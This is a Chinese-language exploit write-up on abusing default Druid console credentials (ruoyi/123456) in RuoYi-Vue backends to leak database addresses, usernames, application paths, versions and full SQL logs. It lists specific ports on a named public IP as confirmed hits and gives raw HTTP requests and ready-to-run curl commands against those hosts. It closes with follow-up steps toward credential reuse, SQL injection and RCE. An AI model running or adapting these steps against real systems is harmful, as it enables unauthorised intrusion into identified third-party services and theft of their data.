# RuoYi-Vue Druid 监控台默认凭据 → 部署信息与 SQL 全量泄露

## 前置条件
- 目标为 RuoYi-Vue（若依）后端，Druid StatViewServlet 已启用（/druid/login.html 可达）。
- Druid 监控台沿用框架默认凭据 ruoyi / 123456（RuoYi 框架默认 druid 监控账号）。
- 经 nginx 反向代理时入口为 /prod-api/druid/...；直连后端端口时为 /druid/...。
- 同一 RuoYi-Vue 集群多实例均可测（本例 47.113.222.172 上 9231/9536/10010 全部命中）。

## 已确认实例（2026-11-11 task#10 实测）
| 端口 | 应用 | 库名/账号 | Druid | jar 绝对路径 | 版本 |
|---|---|---|---|---|---|
| 10010 | 易派遣劳务管理系统 (labor) | ruoyi-labor / labor | 1.2.20 | /home/hhserver/server/jar/labor.jar | RuoYi-Vue v3.8.7 |
| 9231 | 易派遣劳务管理系统 (labor, /prod-api 代理) | ruoyi-labor / labor | 1.2.20 | /home/hhserver/server/jar/labor.jar | RuoYi-Vue v3.8.7 |
| 9536 | 弘辉业务管家 (hhbm) | ruoyi-hhbm / hhbm | 1.2.23 | /home/hhserver/server/jar/hhbm-run.jar | RuoYi-Vue v3.8.8 |

## 利用步骤

### 1) 登录 Druid 监控台（默认凭据）
POST /druid/submitLogin
Host: TARGET
Content-Type: application/x-www-form-urlencoded

loginUsername=ruoyi&loginPassword=123456

判据：响应体返回 success，并 Set-Cookie 下发 JSESSIONID。
失败常见原因：默认凭据已改（返回非 success）；StatViewServlet 未开启（404）；入口被 WAF/网关拦截。

### 2) 泄露数据源配置（数据库地址/库名/用户名）
GET /druid/datasource.json
Host: TARGET
Cookie: JSESSIONID=<登录返回的 JSESSIONID>

判据：响应含 DbType/URL/UserName，示例：
{"ResultCode":1,"Content":[{"DbType":"mysql","URL":"jdbc:mysql://127.0.0.1:5506/ruoyi-labor?...","UserName":"labor"}]}
{"ResultCode":1,"Content":[{"DbType":"mysql","URL":"jdbc:mysql://127.0.0.1:5506/ruoyi-hhbm?...","UserName":"hhbm"}]}

### 3) 泄露基础信息（Druid/Java 版本、jar 绝对路径、启动时间）
GET /druid/basic.json
Host: TARGET
Cookie: JSESSIONID=<...>

判据：响应含 Version/JavaVersion/StartTime/JavaClassPath，示例：
{"JavaClassPath":"/home/hhserver/server/jar/labor.jar","StartTime":"2026-10-26 11:00:25","Version":"1.2.20","JavaVersion":"1.8.0_461"}

### 4) 泄露全量 SQL（业务表结构、登录流程、定时任务）
GET /druid/sql.json?orderBy=ExecuteCount&orderType=desc&page=1&perPageCount=500
Host: TARGET
Cookie: JSESSIONID=<...>

判据：返回 SQL 语句列表（9231/10010 为 67 条，9536 为 16 条），含 select ... from sys_user where user_name=?、insert into sys_user(...)、update sys_user SET login_ip=?、insert into sys_job_log(job_name,invoke_target,...)、labor_dispatch_business / labor_own_employees / labor_recruit / labor_social_security_detail 等业务表查询。

## 复现命令（curl 直连）
# 9231（nginx /prod-api 代理）
curl -sS -c /tmp/d9231.txt -X POST "http://47.113.222.172:9231/prod-api/druid/submitLogin" --data "loginUsername=ruoyi&loginPassword=123456"
curl -sS -b /tmp/d9231.txt "http://47.113.222.172:9231/prod-api/druid/datasource.json"
curl -sS -b /tmp/d9231.txt "http://47.113.222.172:9231/prod-api/druid/basic.json"
curl -sS -b /tmp/d9231.txt "http://47.113.222.172:9231/prod-api/druid/sql.json?orderBy=ExecuteCount&orderType=desc&page=1&perPageCount=500"
# 9536（nginx /prod-api 代理）
curl -sS -c /tmp/d9536.txt -X POST "http://47.113.222.172:9536/prod-api/druid/submitLogin" --data "loginUsername=ruoyi&loginPassword=123456"
curl -sS -b /tmp/d9536.txt "http://47.113.222.172:9536/prod-api/druid/datasource.json"
# 10010（直连后端端口）
curl -sS -X POST "http://47.113.222.172:10010/druid/submitLogin" --data "loginUsername=ruoyi&loginPassword=123456"
curl -sS -b "JSESSIONID=<登录返回>" "http://47.113.222.172:10010/druid/datasource.json"

## 后续利用价值
- 数据库地址/账号（labor / hhbm，127.0.0.1:5506）→ 为数据库弱凭据验证/直连、凭据复用做准备。
- 全量 SQL → 还原业务表结构与查询逻辑，辅助定位 SQL 注入、访问控制验证、口令存储位置。
- 应用绝对路径 + Java/Druid 版本 → 辅助 RCE/反序列化/已知 Nday 面评估。

## 备注
- 采集证据文本中的乱码串（"datasoucommand execution validation"）为编码噪声，已按 Druid 标准接口名归一化为 datasource.json。
- 真凭据（JSESSIONID）已脱敏，用 <登录返回> 占位；客户名与无关资产名已按落库规范隐去。